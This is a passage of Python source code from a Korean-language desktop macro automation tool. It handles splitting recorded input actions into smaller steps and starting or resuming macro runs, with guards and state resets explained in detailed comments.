        source_wait = dict(source, interval=source.get("interval", 1.0))
        fixed = self._calculate_action_wait_time(source_wait, 0) if mode == "fixed" else None
        if fixed == 0:
            return True

        repeats = tail.get("loop_mode") == "count" and self._int_or(tail.get("loop_count", 1), 1) > 1
        if repeats or tail.get("interval_mode") != "fixed":
            return False

        tail_gap = self._calculate_action_wait_time(tail, 0)
        if fixed is not None:
            tail["interval"], tail["interval_unit"] = tail_gap + fixed, "s"
            return True

        if tail_gap:
            child = self.actions[tail["action_id"]]
            if child.get("type") not in ("record", "multi"):
                return False
            # Generated recorded slots use seconds. Put the last gap back inside the action.
            child["intervals"][-1] += tail_gap * self._recording_playback_speed(child)

        tail["interval_mode"] = mode
        tail["interval"] = source_wait["interval"]
        tail["interval_unit"] = source.get("interval_unit", "s")
        for field in (
            "interval_min", "interval_min_unit", "interval_max", "interval_max_unit",
            "sequence_type", "seq_start", "seq_step", "seq_custom",
            "interval_expression", "interval_expr_unit",
        ):
            if field in source:
                tail[field] = source[field]
        return True

    CUSTOM_ORDER_REFUSAL = ("이 사이클은 사용자 지정 순서로 실행돼 여기서 분리할 수 없습니다. "
                            "스크립트 모드에서 그 사이클의 order=를 삭제한 뒤 분리하세요.")
    REPEAT_REFUSAL = "반복하도록 설정한 녹화는 분리할 수 없습니다. 해당 액션의 반복을 1번으로 변경한 뒤 다시 시도하세요."

    def _step_repeats(self, step):
        return (step.get("loop_mode") == "duration"
                or step.get("loop_mode") == "count" and self._int_or(step.get("loop_count", 1), 1) > 1)

    def _runs_in_custom_order(self, cycle_index):
        """order="2-1"처럼 줄 번호로 순서를 정한 사이클인가. 줄이 늘면 번호가 다른 줄을 가리켜, 나누기만 했는데
        뒤 액션이 빠지거나 앞 액션이 두 번 돈다(2026-12-22 재현) - 줄 수를 바꾸는 나누기는 하지 않는다."""
        return (0 <= cycle_index < len(self.cycles)
                and bool(str(self.cycles[cycle_index].get("action_order_str") or "").strip()))

    def split_record_action(self, cycle_index, step_index):
        """Splits the record-type action referenced by cycles[cycle_index]['actions'][step_index]
        into an ordered run of homogeneous, block/script-mode-friendly steps wrapped in a
        record_group_start/end marker pair (mirrors trigger_end - purely structural, see
        _execute_cycle_logic), replacing that one step in place. Non-destructive: the original
        record action stays in self.actions/action_order untouched (existing undo/redo via
        save_snapshot covers reversibility; the pool's own delete button already knows how to
        scrub an orphaned action id from every cycle reference if the user wants to clean it up)."""
        with self.lock:
            if not (0 <= cycle_index < len(self.cycles)) or self._runs_in_custom_order(cycle_index):
                return None
            steps = self.cycles[cycle_index].setdefault("actions", [])
            if not (0 <= step_index < len(steps)):
                return None
            step = steps[step_index]
            if not isinstance(step, dict) or "action_id" not in step:
                return None
            action = self.actions.get(step["action_id"])
            if not action or action.get("type") != "record":
                return None

            events = self._reconstruct_record_events(action)
            if not events:
                return None
            runs = self._group_consecutive_record_events(events)
            name_prefix = action.get("name", "화면 녹화")

            new_steps = [{"type": "record_group_start", "label": name_prefix}]
            first_key = True
            for run in runs:
                child_step = self._build_step_for_record_run(run, name_prefix, action)
                new_steps.append(child_step)
                if first_key and run[0]["kind"] == "key" and any(
                        event["btn"] in ("key_tap", "key_down") for event in run):
                    self._copy_recorded_keyboard_context(action, self.actions[child_step["action_id"]])
                    first_key = False
            new_steps.append({"type": "record_group_end"})

            for new_step in new_steps:
                if not step_is_enabled(step):
                    new_step["enabled"] = False
                if "action_id" in new_step:
                    child = self.actions[new_step["action_id"]]
                    child["coord_space"] = action.get("coord_space", "absolute")
                    if action.get("input_mode") == "background":
                        child["input_mode"] = "background"
                    # 사용자가 정한 '되돌릴 수 없는 동작' 표시를 잃으면 AI가 길을 정한 뒤 그 앞에서 멈추지 않는다.
                    if isinstance(action.get("irreversible"), bool):
                        child["irreversible"] = action["irreversible"]

            # **그 스텝에 걸려 있던 설정을 조용히 버리지 않는다.** 쪼개기는 구조만 바꾸는
            # 일인데, "이 녹화를 3번 반복"이 사라지면 쪼갠 것만으로 매크로가 다르게 돈다.
            #
            # 반복은 **옮길 수 있을 때만** 옮긴다. 쪼갠 결과가 여러 덩어리면 3×(가 다음 나)와
            # 3×가 다음 3×나는 서로 다른 일이라, 각 덩어리에 3을 붙이면 틀린 매크로가 된다.
            # 덩어리가 하나이고 그 덩어리가 제 반복을 안 쓰고 있을 때만 그대로 옮기고
            # (키 연타 덩어리는 loop_count를 제 몫으로 이미 쓴다), 나머지는 알린다.
            실행할것 = [s for s in new_steps if "action_id" in s]
            옮긴것, 못옮긴것 = [], []
            if not self._carry_split_recording_wait(step, 실행할것[-1]):
                못옮긴것.append("액션 뒤 대기")
            반복 = step.get("loop_mode", "once")
            횟수 = self._int_or(step.get("loop_count", 1), 1)
            if 반복 == "count" and 횟수 > 1:
                하나 = 실행할것[0] if len(실행할것) == 1 else None
                # 키 하나를 한 번 누르는 덩어리도 "count 1"로 만들어지지만 제 몫의 반복은 없다.
                제반복을_안쓴다 = (
                    하나 is not None
                    and (하나.get("loop_mode") or "once") in ("once", "count")
                    and self._int_or(하나.get("loop_count", 1), 1) <= 1)
                if 제반복을_안쓴다:
                    하나["loop_mode"], 하나["loop_count"] = "count", 횟수
                    옮긴것.append(f"{횟수}번 반복")
                else:
                    못옮긴것.append(f"{횟수}번 반복")
            elif 반복 == "duration":
                못옮긴것.append("시간만큼 반복")
            if action.get("retry_enabled"):
                # 마지막 조각에 붙이면 다시 시도할 때 그 조각만 되풀이한다 - 다른 일이라 알리고 사용자가 정하게 한다.
                못옮긴것.append("성공 확인")
            if step.get("memo"):
                못옮긴것.append("메모")

            steps[step_index:step_index + 1] = new_steps
            return {"group_count": len(runs), "label": name_prefix,
                    "carried": 옮긴것, "dropped": 못옮긴것}

    # 화면 녹화 액션의 이벤트마다 한 칸씩 가진 나란한 목록. 녹화 편집기(main.js _recArrays)와 같다.
    RECORD_PARALLEL_FIELDS = ("coords", "buttons", "intervals", "interval_units", "keys",
                              "durations", "paths", "click_snap_slots")
    # 재생이 아는 입력 종류. 다른 이름이 적힌 입력은 재생이 왼쪽 클릭으로 한다.
    RECORD_INPUT_KINDS = frozenset(("left", "right", "middle", "double", "scroll_up", "scroll_down", "move",
                                    "key_tap", "key_down", "key_up", "drag", "drag_end"))

    @classmethod
    def unknown_recording_input(cls, action):
        """녹화·다중 클릭에서 재생이 모르는 종류가 적힌 첫 입력의 자리(0부터). 없으면 None."""
        buttons = action.get("buttons") if action.get("type") in ("record", "multi") else None
        return next((i for i, kind in enumerate(buttons if isinstance(buttons, list) else [])
                     if not isinstance(kind, str) or kind not in cls.RECORD_INPUT_KINDS), None)

    def split_record_action_at(self, cycle_index, step_index, at):
        """녹화를 at번 이벤트 앞에서 둘로 나눈다 → ({...}, None) 또는 (None, 사용자에게 보일 까닭).

        녹화 편집기의 '지운 자리'에서 쓴다. 클릭·키를 지운 자리는 재생할 때 화면이 녹화 때와 달라질 수 있어,
        사용자가 그 사이에 기다리기·AI 판단 같은 단계를 넣을 수 있게 앞뒤 두 녹화 줄로 가른다.
        블록용 나누기(split_record_action)와 달리 그 밖의 모양은 그대로다: 이벤트·대기·클릭 사진·설정이 같다.

        - 이 줄만 바꾼다. 같은 녹화를 다른 곳(다른 줄·트리거)도 쓰면 앞·뒤 둘 다 새 액션으로 만들고
          원래 녹화는 그쪽을 위해 그대로 둔다. 이 줄만 쓰면 앞쪽은 원래 액션에 남긴다(액션 목록에 고아가 안 남게).
        - 반복이 걸린 줄은 나누지 않는다: 3×(앞+뒤)와 3×앞 다음 3×뒤는 다른 일이다.
        - 드래그 시작·끝이나 누른 채인 키 사이는 나누지 않는다: 한쪽만 남으면 사이에 넣은 단계 동안 끌리거나 눌린 채다.
        - 앞 녹화의 마지막 대기(지운 시간이 얹힌 대기)는 앞쪽에 남고, 줄 뒤 대기는 뒤쪽 줄로 옮긴다.
        - 성공 확인(다시 시도)은 뒤쪽에만 남긴다. 뒤쪽의 한/영 상태는 앞쪽에서 바꾼 것을 반영한다."""
        import copy
        import json
        with self.lock:
            if not (0 <= cycle_index < len(self.cycles)):
                return None, "사이클을 찾을 수 없습니다."
            if self._runs_in_custom_order(cycle_index):
                return None, self.CUSTOM_ORDER_REFUSAL
            steps = self.cycles[cycle_index].setdefault("actions", [])
            if not (0 <= step_index < len(steps)):
                return None, "분리할 줄을 찾을 수 없습니다."
            step = steps[step_index]
            if isinstance(step, str):
                step = self._make_cycle_step(step)
            if not isinstance(step, dict) or "action_id" not in step:
                return None, "분리할 줄을 찾을 수 없습니다."
            aid = step["action_id"]
            action = self.actions.get(aid)
            if not action or action.get("type") != "record":
                return None, "화면 녹화 액션만 분리할 수 있습니다."
            buttons = self._recording_list(action, "buttons")
            count = len(self._recording_list(action, "coords"))
            if not isinstance(at, int) or not (0 < at < count):
                return None, "녹화의 처음이나 끝에서는 분리할 수 없습니다."
            if self._step_repeats(step):
                return None, self.REPEAT_REFUSAL
            if at - 1 < len(buttons) and buttons[at - 1] == "drag":
                return None, "드래그의 시작과 끝 사이에서는 분리할 수 없습니다."
            held = set()          # 꾹 누르면 key_down이 여러 번 온다 - 뗌 하나로 모두 끝난다
            hangul_taps = caps_taps = 0
            keys = self._recording_list(action, "keys")
            for i in range(min(at, len(buttons))):
                key = keys[i] if i < len(keys) else ""
                name = _recorded_key_identity(key)
                if buttons[i] == "key_up":
                    held.discard(name)
                    continue
                if buttons[i] not in ("key_down", "key_tap"):
                    continue
                if name not in held and window_utils.is_hangul_toggle_key(key, "0412"):
                    hangul_taps += 1
                if name not in held and name == "caps lock":
                    caps_taps += 1
                if buttons[i] == "key_down":
                    held.add(name)
            if held:
                return None, "키를 누른 채인 위치에서는 분리할 수 없습니다. 그 키를 뗀 뒤의 위치에서 분리하세요."

            def cut(source, lo, hi):
                part = copy.deepcopy(source)
                for field in self.RECORD_PARALLEL_FIELDS:
                    if isinstance(part.get(field), list):
                        part[field] = part[field][lo:hi]
                self._prune_record_click_pictures(part)
                return part

            # 이 줄 말고도 이 녹화를 부르는 곳이 있는가(다른 줄·트리거의 '→ 액션').
            places = [getattr(self, "cycles", []), getattr(self, "global_sequence", []),
                      getattr(self, "global_monitors", [])]
            shared = json.dumps(places, ensure_ascii=False, default=str).count(json.dumps(aid)) > 1
            base_name = action.get("name") or "화면 녹화"
            head = cut(action, 0, at)
            tail = cut(action, at, None)
            # 성공 확인은 녹화가 **다 끝난 뒤**의 화면을 본다. 앞쪽에도 남기면 아직 나올 수 없는 결과를 기다리다
            # 앞쪽 클릭을 재시도 횟수만큼 되풀이한다('보내기'가 여러 번 나간다).
            retry_moved = head.get("retry_enabled") is True
            for field in [f for f in head if f.startswith("retry_")]:
                del head[field]
            # 한/영 상태는 녹화의 첫 키 때 것이다. 앞쪽에서 한/영을 홀수 번 바꿨으면 뒤쪽은 반대 상태에서 시작한다.
            if hangul_taps % 2 and isinstance(tail.get("ime_hangul"), bool):
                tail["ime_hangul"] = not tail["ime_hangul"]
            if caps_taps % 2 and isinstance(tail.get("caps_lock"), bool):
                tail["caps_lock"] = not tail["caps_lock"]
            tail_id = str(__import__("uuid").uuid4())
            tail["id"] = tail_id
            tail["name"] = self._get_unique_action_name(f"{base_name} (뒤)")
            if shared:
                head_id = str(__import__("uuid").uuid4())
                head["id"] = head_id
                head["name"] = self._get_unique_action_name(f"{base_name} (앞)")
            else:
                head_id = aid
            order = self.action_order
            spot = order.index(aid) + 1 if aid in order else len(order)
            self.actions[tail_id] = tail
            order.insert(spot, tail_id)
            if shared:
                self.actions[head_id] = head
                order.insert(spot, head_id)
            else:
                self.actions[aid] = head

            head_step = copy.deepcopy(step)
            head_step["action_id"] = head_id
            head_step["interval_mode"], head_step["interval"], head_step["interval_unit"] = "fixed", 0.0, "s"
            tail_step = copy.deepcopy(step)
            tail_step["action_id"] = tail_id
            tail_step.pop("memo", None)
            steps[step_index:step_index + 1] = [head_step, tail_step]
            return {"source_id": aid, "head_id": head_id, "tail_id": tail_id, "head_name": head["name"],
                    "tail_name": tail["name"], "step_index": step_index, "copied": shared,
                    "retry_moved": retry_moved}, None

    def _prune_record_click_pictures(self, action):
        """나눈 녹화에 남은 이벤트가 쓰는 클릭 사진만 남긴다(_recorded_click_picture가 찾는 열쇠와 같은 규칙)."""
        snaps = action.get("click_snaps")
        if not isinstance(snaps, dict):
            return
        slots = action.get("click_snap_slots")
        if isinstance(slots, list):
            used = {key for key in slots if isinstance(key, str)}
        else:
            used = set()
            coords = self._recording_list(action, "coords")
            for i, button in enumerate(self._recording_list(action, "buttons")):
                point = self._saved_coordinate_pair(coords[i]) if i < len(coords) else None
                if point is not None:
                    used.add(self._click_snap_key(button, *point))
        action["click_snaps"] = {key: picture for key, picture in snaps.items() if key in used}

    RESUME_AT = ("row", "step", "after", "next")

    def start_macro(self, dry_run=False, step_mode=False, resume_from_stop=False, restore_variables=False,
                     start_cycle_index=None, start_step_index=None, run_inputs=None, resume_at="row"):
        """resume_at(이어서 할 때): row = 멈춘 행(바퀴)을 처음부터(옛 동작), step = 멈춘 단계부터,
        next = 다음 행부터. 멈춘 자리에 단계·행 정보가 없으면 row로 돈다."""
        with self._run_start_lock:
            self.last_start_refusal = None
            if recording_media.preview_open():
                self._refuse_start("장면 미리보기를 닫은 뒤 매크로를 실행하세요.")
                return False
            return self._start_macro_locked(
                dry_run=dry_run,
                step_mode=step_mode,
                resume_from_stop=resume_from_stop,
                restore_variables=restore_variables,
                start_cycle_index=start_cycle_index,
                start_step_index=start_step_index,
                run_inputs=run_inputs,
                resume_at=resume_at,
            )

    def _refuse_start(self, message):
        """시작하지 않는 까닭을 알리고 기억한다 - 앱의 '실행 시작 실패' 창이 이 문구를 그대로 보여 준다
        (2026-11-08 실제 화면: 창에는 '화면의 안내를 확인하세요'만 뜨고 까닭은 창 뒤 실행 로그에 있었다)."""
        self.last_start_refusal = str(message)
        if self.update_status:
            self.update_status(message)

    def _start_macro_locked(self, dry_run=False, step_mode=False, resume_from_stop=False,
                            restore_variables=False, start_cycle_index=None,
                            start_step_index=None, run_inputs=None, resume_at="row"):
        if self.is_running:
            return False
        if (getattr(self, "is_recording", False)
                or getattr(self, "_record_starting", False)):
            # 녹화 중 실행을 막는다. start_recording은 반대 방향(실행 중 녹화 시작)만 막고 있어서,
            # 이 가드가 없으면 매크로가 만들어내는 합성 클릭이 그대로 녹화에 섞여 들어간다 -
            # 녹화본이 오염되는데 사용자가 원인을 찾을 방법이 없다.
            self._refuse_start("녹화 중에는 매크로를 시작할 수 없습니다. 먼저 F8로 녹화를 종료하세요.")
            return False
        if str(getattr(self, "state", "IDLE")).startswith("WAITING_"):
            self._refuse_start("좌표·키 입력 캡처 중에는 매크로를 시작할 수 없습니다. ESC로 캡처를 종료하세요.")
            return False
        if resume_from_stop and not dry_run and self.valid_stop_point() is None:
            # '이어서'를 눌렀는데 그 자리가 이 매크로의 것이 아니다. 처음부터 몰래 돌리지 않는다 -
            # 이미 입력한 것을 또 입력하게 된다. 사용자가 처음부터 시작을 골라야 한다.
            self._refuse_start("⚠️ 정지한 뒤 다른 매크로를 열었거나 매크로를 수정해서 이어서 할 수 없습니다. "
                                   "처음부터 하려면 ▶ 매크로 시작에서 '처음부터'를 선택하세요.")
            self.last_stop_point = None
            return False
        # 지난 실행에서 남은 신호를 버린다. 안 그러면 어제 온 "완료" 신호로 오늘 매크로가
        # 첫 트리거를 그냥 통과해버린다.
        self.clear_signals()
        # "한 번만 알림"(once_key)의 기억도 실행 단위로 리셋한다. 프로세스 전체에 걸쳐
        # 기억하고 있으면, 아침 실행에서 한 번 뜬 실패가 저녁 실행에서 다시 나도 영영
        # 안 알린다 - 앱을 며칠씩 켜두는 사용 방식에서는 사실상 "처음 한 번만" 알리는 셈이라
        # 도배 방지의 취지를 넘어 실패 자체를 감춘다.
        self._notified_once_keys = set()
        # 지난 실행의 실패 요약도 지운다. 안 지우면 새로 시작한 실행 화면에 예전 실패가
        # 그대로 붙어 있어서, 방금 실패한 것처럼 보인다.
        self.last_failure = None
        self.stop_cause = None          # 엔진 스스로 멈춘 까닭(🖐 마우스 잡음 등) - 실행 일지의 '누가'(4차 점검 B3)
        self.stop_note = ""             # 대기 시간이 지나 정지했으면 그 사실 한 줄(_apply_timeout_directive)
        self._behavior_hint_given = False   # 📰 바뀐 규칙 짚기는 실행마다 첫 실패에서 한 번(4차 점검 F2)
        self._current_step = None
        self._current_step_index = None
        self._current_step_raw_index = None
        self._failure_screenshot = None
        self._failure_target_images = []
        if self.failure_callback:
            try:
                self.failure_callback(None)
            except Exception:
                pass
        # 조건이 "직전 폴링에 보였는지"의 기억도 실행 단위로 리셋한다. 이게 남아 있으면
        # "나타날 때 감지"(appear)가 두 번째 실행부터 발동하지 않는다: 1회차가 끝난 시점에
        # 대상이 화면에 떠 있었다면 그 True가 그대로 남아, 2회차 첫 폴링이 "이미 있던 것"으로
        # 보고 넘어간다(안 없어졌으니 나타난 적도 없다는 판정). 앱을 껐다 켜야만 다시
        # 걸리는데, 사용자 눈에는 "가끔 트리거가 안 먹는다"로만 보인다.
        # disappear도 같은 이유로 반대 방향의 오작동을 낸다.
        self.condition_states = {}
        # ⏰ 시간 조건의 '언제부터 지켜봤나·어느 회차를 썼나'도 실행마다 새로 센다(_time_catch_up). **감시 스레드를 시작하기 전에**
        # 비운다 - 실행 스레드에서 비우면, 정각에 시작했을 때 감시가 방금 적은 '이 회차는 썼다'가 지워져 두 번 실행된다.
        self._time_watch = {}
        self._time_sync_cache = {}       # 서버 시각은 실행마다 새로 받는다 - 지난 실행의 실패를 이어 쓰지 않게
        with self._agent_decision_lock:
            self._agent_decisions = {}
            self._active_agent_checkpoint = None
            self._agent_decision_event.clear()
        prev_thread = getattr(self, "macro_thread", None)
        if prev_thread is not None and prev_thread.is_alive():
            # stop_macro()'s join should normally prevent this, but guard anyway: starting a
            # second _macro_loop while a previous one hasn't fully exited yet would have both
            # threads share the same is_running flag, and whichever hits its own exit condition
            # first (count/duration limit, an exception) would silently kill the OTHER run too -
            # this was the root cause of "start does nothing after a few start/stop cycles."
            self._refuse_start("이전 실행이 아직 정지 처리 중입니다. 잠시 후 다시 시도하세요.")
            return False

        previous_condition_thread = getattr(self, "condition_thread", None)
        self._condition_stop_event.set()
        if (previous_condition_thread is not None and previous_condition_thread.is_alive()
                and previous_condition_thread is not threading.current_thread()):
            previous_condition_thread.join(timeout=1.5)
            if previous_condition_thread.is_alive():
                self._refuse_start("이전 조건 감시가 아직 정지 처리 중입니다. 잠시 후 다시 시도하세요.")
                return False
        self._condition_stop_event = threading.Event()

        with self.lock:
            has_any = False
            for cyc in self.cycles:
                if cyc.get("actions"):
                    has_any = True
                    break
            if not has_any and not self.conditions:
                self._refuse_start("등록된 액션 또는 조건이 없습니다.")
                return False

            # 실제로 실행되는 것은 cycles가 아니라 "전체 실행 시퀀스"다. 위 검사는 사이클에 액션이
            # 있는지만 보기 때문에, 사이클을 열심히 만들어놓고 전체 실행 관리에 배치하지 않은
            # (초보자가 가장 흔히 밟는) 상태를 통과시켜버린다. 그 경우 _macro_loop의 for가 0번
            # 돌면서 아무 일도 안 하는 채로 무한 반복만 하게 된다 - 화면엔 "실행 중"만 뜨고
            # 사용자는 원인을 알 수 없다. 여기서 미리 막고 어디를 고쳐야 하는지 알려준다.
            if not self._get_sequence_to_run():
                self._refuse_start("실행할 사이클이 없습니다. 왼쪽 '세부 편집'의 '전체 실행 관리' 탭에서 실행 순서에 사이클을 추가하세요.")
                return False
            # 비어 있지는 않은데 **항목이 전부 잘못돼 있으면** 같은 증상이 난다 - 루프가
            # 모든 항목을 건너뛰며 헛돈다. 같은 자리에서 막고, 무엇이 잘못됐는지 짚어 준다.
            문제들 = [self._sequence_item_problem(item)
                    for item in self._get_sequence_to_run()]
            if all(문제들):
                self._refuse_start(
                        f"전체 실행 순서에 실행할 수 있는 항목이 없습니다 — {문제들[0]}. "
                        f"왼쪽 '세부 편집'의 '전체 실행 관리' 탭에서 항목을 다시 선택해 주세요.")
                return False

        # 입력 선언이 있으면 **시작하기 전에** 값을 확정한다. 빠진 필수 입력이 있으면 시작하지
        # 않는다 - 빈 텍스트·0으로 대신 돌지 않는다(서버·AI 실행기가 먼저 같은 검사를 하고, 이것은
        # 그 입구를 거치지 않는 길을 위한 마지막 그물이다).
        prepared_inputs = self._prepare_run_inputs(run_inputs, dry_run)
        if prepared_inputs is None:
            return False
        self.dry_run = dry_run
        self._dry_run_variable_originals = dict(self.variables) if dry_run else None
        self._dry_run_variable_outputs = {}
        self.dry_run_answer = None
        self.dry_run_step_count = 0
        # Step mode is real execution, so it's never combined with dry_run's simulation.
        self.step_mode = step_mode and not dry_run
        self.step_gate = threading.Event()  # fresh per run - a leftover set() from a previous
                                             # run would otherwise skip this run's first gate
        # 일시중지 상태와 실행 시간 기준은 실행 단위로 초기화한다. 화면에는 실제 시작 시각을
        # 보내되, 시간 제한 판정은 시스템 시계 변경에 영향받지 않는 monotonic 시계를 쓴다.
        self.is_paused = False
        self._pause_total = 0.0
        self._pause_spans = []          # 이번 실행에서 일시정지했던 구간(벽시계) - 예약을 놓친 이유를 말할 때 쓴다
        self._paused_since = 0.0
        self._paused_since_mono = 0.0
        self._overlay_forced_by_pause = False
        self.pending_stop_level = None
        self._normal_completion = False
        self._pause_gate.set()
        self.global_start_time = time.time()
        self._global_start_mono = self._now()

        # 정체 감시는 실행 단위로 리셋한다. 지난 실행에서 남은 변경 시각을 그대로 쓰면 이번
        # 실행이 시작하자마자 "몇 시간째 정체"로 오탐한다. 시작 시각은 아직 한 번도 안 바뀐
        # 변수의 기준점이 된다 (_check_variable_stall 참고).
        self._var_last_changed = {}
        self._stall_alert_fired = None
        self._var_last_moved = {}
        self._var_start_values = {}
        self._stall_last_check_mono = 0.0
        self._stall_waited = 0.0
        self._stall_watch_start_mono = self._stall_now()

        # 실행 입력을 싣고, 같은 이름 변수의 시작값을 넣는다. 바로 아래 "중단 지점부터 재개"가
        # 변수를 되살리면 그 값이 이긴다(되살리기가 이것보다 뒤에 있다).
        self._apply_run_inputs(*prepared_inputs)

        # 중단 지점부터 재개: last_stop_point에 담긴 "전역 시퀀스에서 몇 번째 항목이었는지"를
        # _macro_loop가 이번 실행 한 번만 소비하도록 넘겨준다. 저장된 인덱스가 지금 시퀀스
        # 길이를 벗어나면(그 사이 사이클을 지우거나 순서를 바꾼 경우) 조용히 무시하고
        # 처음부터 시작한다 - 엉뚱한 위치로 건너뛰는 것보다 안전하다.
        # _current_seq_item_index도 여기서 비워둔다: 스레드가 실제로 for 루프를 한 번도 못
        # 돌기 전에 초고속으로 정지되는 극단적인 경우, 이전 실행의 낡은 위치가 이번 실행의
        # 중단 지점인 것처럼 잘못 기록되는 것을 막는다.
        self._resume_skip_index = None
        self._resume_run_count = None
        self._current_seq_item_index = None
        self._current_state_is_temp = False
        self._start_action_cycle_index = None
        self._start_action_a_idx = None
        self._resume_cycle_run = None
        self._resume_item_runs = 0
        self._resume_step_name = ""
        self._resume_step_more = {}
        self._action_runs_done = 0
        self._stop_frame = None
        self._stop_frame_ready = False
        self._stop_item_runs = 0
        if resume_from_stop and self.last_stop_point:
            seq_len = len(self._get_sequence_to_run())
            idx = self.last_stop_point.get("sequence_item_index", 0)
            if 0 <= idx < seq_len:
                self._resume_skip_index = idx
                self._resume_run_count = self.last_stop_point.get("global_run_count", 0)
                self._resume_item_runs = int(self.last_stop_point.get("item_run_count") or 0)   # 옛 파일에는 없다
                if self.last_stop_point.get("cycle_run_count"):
                    item = self._get_sequence_to_run()[idx]
                    self._resume_cycle_run = (
                        self._reference_index(item.get("cycle_index", 0), len(self.cycles)),
                        int(self.last_stop_point["cycle_run_count"]))
                where = resume_at if resume_at in self.RESUME_AT else "row"
                item = self._get_sequence_to_run()[idx]
                c_resume = (self._reference_index(item.get("cycle_index", 0), len(self.cycles))
                            if isinstance(item, dict) and item.get("type", "cycle") == "cycle" else None)
                point = self.last_stop_point
                target = None
                if where in ("step", "after") and c_resume is not None and isinstance(point.get("step_a_idx"), int):
                    # 멈춘 단계부터: '특정 액션부터 시작'과 같은 건너뛰기를 이어 가는 그 바퀴에 한 번 쓴다.
                    target = {"a_idx": point["step_a_idx"], "pos": point.get("step_pos"),
                              "runs": point.get("step_runs") or 0, "name": point.get("step_name")}
                    if where == "after" and point.get("step_unsure") and "step_after" in point:
                        target = point["step_after"]        # 사람이 '이미 실행됐다'고 확인했다. None이면 마지막 액션이었다
                        if target is None:
                            where = "next"
                if target:
                    self._start_action_cycle_index = c_resume
                    self._start_action_a_idx = int(target["a_idx"])
                    self._resume_step_name = str(target.get("name") or "")
                    self._resume_step_more = {"pos": target.get("pos"), "runs": int(target.get("runs") or 0)}
                elif where == "next" and c_resume is not None:
                    self._resume_cycle_run = (c_resume, int(point.get("cycle_run_count") or 0) + 1)
                elif where == "next":                       # 트리거를 건너뛰고 다음 순서부터
                    if idx + 1 < seq_len:
                        self._resume_skip_index = idx + 1
                    else:                                   # 마지막 순서였다 - 전체 반복의 다음 회차부터
                        self._resume_skip_index, self._resume_run_count = None, int(self._resume_run_count or 0) + 1
                if restore_variables:
                    restored = dict(self.last_stop_point.get("variables", {}))
                    # 이번 실행에 넣은 입력값이 이긴다 - 입력 창에 '6월.xlsx'를 적었는데 지난 값 '5월'로
                    # 돌면 안 된다.
                    for name in getattr(self, "_run_inputs", {}) or {}:
                        if name in self.variables:
                            restored[name] = self.variables[name]
                    self.variables = restored
                if self.update_status:
                    label = self.last_stop_point.get("label", "")
                    self.update_status(f"⏯ 중단 지점부터 이어서 시작합니다: {label}")
            elif self.update_status:
                self.update_status("⚠️ 이전 중단 위치가 더 이상 유효하지 않아 처음부터 시작합니다.")
        elif start_cycle_index is not None:
            # 특정 액션부터 시작: 전역 시퀀스에서 그 사이클을 찾아 거기까지는 건너뛰고
            # (_resume_skip_index 재사용), 그 사이클 안에서는 지정한 액션부터 실행하도록
            # current_actions[] 기준 인덱스로 변환해 둔다 (raw 인덱스는 그대로 못 쓴다 -
            # trigger_end/record_group_start/end 같은 구조 마커가 인덱스를 밀기 때문).
            seq = self._get_sequence_to_run()
            seq_idx = next(
                (i for i, item in enumerate(seq)
                 if isinstance(item, dict)
                 and item.get("type", "cycle") == "cycle"
                 and item.get("cycle_index", 0) == start_cycle_index),
                None
            )
            if seq_idx is None:
                self._refuse_start("⚠️ 이 사이클이 전체 실행 순서에 없어 시작할 수 없습니다. 먼저 왼쪽 '세부 편집'의 '전체 실행 관리'에 추가하세요.")
                return False
            self._resume_skip_index = seq_idx
            self._resume_run_count = None
            if start_step_index is not None and 0 <= start_cycle_index < len(self.cycles):
                a_idx = self._raw_step_index_to_a_idx(self.cycles[start_cycle_index], start_step_index)
                if a_idx is not None:
                    self._start_action_cycle_index = start_cycle_index
                    self._start_action_a_idx = a_idx
                elif self.update_status:
                    self.update_status("⚠️ 지정한 위치는 실행 가능한 액션이 아니라 사이클 처음부터 시작합니다.")
            if self.update_status:
                cyc_name = self.cycles[start_cycle_index].get("name", f"사이클 {start_cycle_index+1}") if 0 <= start_cycle_index < len(self.cycles) else ""
                self.update_status(f"▶ 지정한 위치부터 시작합니다: {cyc_name}")

        with self._run_finalize_lock:
            self._run_finalized = False
            self._stop_shown_early = False
        self._run_generation += 1
        self.is_running = True
        if self.update_status:
            self.update_status(
                "리허설 실행 중" if dry_run else ("단계별 실행 중" if self.step_mode else "실행 중")
            )

        self.execution_status = {}
        # 단계별 실행은 숨김 설정과 상관없이 띄운다 - '⏭ 다음 단계' 단추가 이 창에만 있어, 플로팅 바를 숨겨 둔 사람은
        # 단계별 실행을 넘길 방법이 없이 정지밖에 못 했다(2026-11-08 실제 화면). 끝나면 늘 닫는다.
        if self.overlay_show_callback and (not self.hide_overlay or self.step_mode):
            try:
                self.overlay_show_callback()
            except Exception as e:
                self._log_and_notify("실행 오버레이 표시 실패 (화면 표시 없이 매크로는 계속 실행됨)", e)

        self.triggered_condition = None

        # Build runtime-only monitors from any "background wait" trigger items in the global
        # sequence. Do not write these derived dictionaries into the persisted macro model:
        # merely pressing Run must not mark a saved workflow as edited.
        self._active_global_monitors = []
        for i, item in enumerate(self.global_sequence):
            if (isinstance(item, dict)
                    and item.get("type") == "trigger"
                    and item.get("is_background")):
                cond_idx = self._reference_index(item.get("condition_index"), len(self.conditions))
                if cond_idx is not None and self.conditions[cond_idx].get("cond_type") == "agent":
                    # AI 판단은 한 번 묻고 답을 기다리는 길이라 배경 감시로는 돌 수 없다(영영 거짓).
                    # 옛 파일에 남은 조합은 열리고 실행도 되지만, 이 감시는 시작하지 않고 말한다.
                    self._warn_step(
                        f"AI 판단 조건 '{self._condition_name_at(cond_idx)}'은(는) 백그라운드 감시에 사용할 수 없어 "
                        f"이 감시는 시작하지 않습니다 (전체 실행 {i + 1}번째 항목)",
                        ValueError("AI 판단은 한 번 확인하고 답을 기다리는 방식이라 뒤에서 계속 감시할 수 없습니다"),
                        once_key=f"bg_agent_monitor:{i}")
                    continue
                monitor = dict(item)
                monitor["id"] = f"seq_{i}"
                monitor["cond_index"] = item.get("condition_index")
                self._active_global_monitors.append(monitor)

        if self._active_global_monitors and dry_run:
            # Background (reflex) triggers run on a continuous watch thread that doesn't fit
            # the "ask once, apply the answer" dry-run model - they're skipped in rehearsal.
            self._emit_dry_run("log", f"⏭ 백그라운드 트리거 {len(self._active_global_monitors)}개는 리허설에서 건너뜁니다.")
        if dry_run:
            self._note_rehearsal_web_all()

        self._var_start_values = dict(self.variables)   # 정체 감시가 첫 변화의 방향을 아는 기준(입력값·이어 하기 값까지 들어간 뒤)
        try:
            condition_thread = None
            if self._active_global_monitors and not dry_run:
                condition_thread = threading.Thread(
                    target=self._condition_monitor_loop,
                    args=(self._condition_stop_event,),
                    daemon=True,
                )
